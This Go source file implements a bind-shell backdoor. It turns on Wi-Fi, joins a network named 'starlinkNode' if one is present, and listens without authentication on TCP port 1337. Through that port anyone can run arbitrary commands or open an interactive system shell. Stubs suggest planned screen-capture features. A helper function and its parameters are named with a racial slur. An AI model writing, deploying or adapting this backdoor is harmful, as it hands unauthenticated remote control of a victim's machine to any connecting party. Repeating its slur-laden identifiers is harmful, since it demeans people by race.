package main

import (
	"bufio"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"runtime"
	"strings"
)

// shout out for @meatballsmogger for his meatproxy abilities big guy big Time
func getSystemDefaultShell() string {
	shell := os.Getenv("SHELL")
	if shell == "" && runtime.GOOS == "linux" {
		return "/bin/bash"
	}
	if shell == "" && runtime.GOOS == "darwin" {
		return "/bin/bash"
	}
	if runtime.GOOS == "windows" {
		return "cmd.exe"
	}
	return "/bin/sh"
}
func check(e error) {
	if e != nil {
		panic(e)

	}
}
func writetothisnigga(thenigga net.Conn, whatweactuallywanttowritetothenigga io.ReadCloser) {
	buf := make([]byte, 1024)
	for {
		n, err := whatweactuallywanttowritetothenigga.Read(buf)
		if n > 0 {
			thenigga.Write(buf[:n])
		} else if err != nil {
			if err == io.EOF {
				return
			}
		}

	}
}
func println(s any) {
	fmt.Println(s)
}

func handleConnection(conn net.Conn) {

	defer conn.Close()
	reader := bufio.NewReader(conn)
	conn.Write([]byte("greetings\n"))
	for {
		input, err := reader.ReadString('\n')
		if err != nil {
			if input == "" {
				conn.Write([]byte("\n"))

			}
		} else {
			words := strings.Fields(strings.TrimSuffix(input, "\n"))
			println(words)
			if len(words) == 0 {
				//who wrote this why we writin " "??
				if err != nil {
					conn.Write([]byte(" "))
				}
				continue
			}

			switch strings.ToLower(words[0]) {
			case "cmd":
				if len(words) < 1 {
					fmt.Println("huh")

				} else {
					cmd := exec.Command(words[1], words[2:]...)

					out, err := cmd.StdoutPipe()
					check(err)

					err = cmd.Start()
					if err != nil {
						println(err)
					}
					buff := make([]byte, 1024)
					for {
						n, err := out.Read(buff)
						if n > 0 {
							conn.Write(buff[:n])
						}
						if err == io.EOF {
							break
						}
						if err != nil {
							check(err)
						}
					}
					cmd.Wait()
				}

			case "quit":
				conn.Write([]byte("end"))
				conn.Close()
			case "shell":
				cmd := exec.Command(getSystemDefaultShell())
				in, err := cmd.StdinPipe()
				if err == nil {
					out, err := cmd.StdoutPipe()
					if err == nil {
						er, err := cmd.StderrPipe()
						if err == nil {
							err = cmd.Start()
							if err == nil {
								go writetothisnigga(conn, out)
								go writetothisnigga(conn, er)

								//host, err := os.Hostname()
								if err != nil {
									//host = "lolcantgethost"
								}
								// junk ?
								//wd, err := os.Getwd()
								//if err != nil {
								//wd = "cantgetwd?"
								//
								//buf := bufio.NewReader(conn)						}
								for {
									//conn.Write([]byte("\n" + host + " $ "))
									_, err = io.Copy(in, conn)
									if err != nil {
										break
									}
								}
							} else {
								conn.Write([]byte("well i cant start the command\n" + err.Error()))
							}
						} else {
							conn.Write([]byte("cant open error pipe\n" + err.Error()))
						}

					} else {
						conn.Write([]byte("cant open output pipe\n" + err.Error()))
					}

				} else {
					conn.Write([]byte("cant open input pipe\n" + err.Error()))
				}

			case "ssX11":
				//this gonna take a lot chatgpt said
			case "sswin":

			default:
				conn.Write([]byte("unknown cmd\n"))
			}

		}

	}

}
func main() {
	//we testin here gng
	if runtime.GOOS != "windows" {
		nmcli := exec.Command("nmcli", "radio", "wifi", "on")
		out, err := nmcli.Output()
		if err != nil {
			println(err)
		}
		fmt.Println("out : " + string(out))

		nmcli.Wait()
		cmd := exec.Command("nmcli", "device", "wifi", "list")
		out, err = cmd.Output()
		if err != nil {
			println(err)
		}
		list := string(out)
		fmt.Println("out : " + list)
		cmd.Wait()
		if list != "" && strings.Contains(list, "starlinkNode") {
			connect := exec.Command("nmcli", "device", "wifi", "connect", "starlinkNode")
			connected, er := connect.Output()
			if er != nil {
				fmt.Println(er)
			}
			out, err := nmcli.Output()
			if err != nil {
				println(err)
			}
			fmt.Println("out : " + string(out))

			nmcli.Wait()
		}
		ln, err := net.Listen("tcp", ":1337")
		check(err)
		defer ln.Close()
		println("listening on port 1337")
		for {
			conn, err := ln.Accept()
			if err != nil {
				println(err)
				continue
			}
			go handleConnection(conn)
		}
	}

}
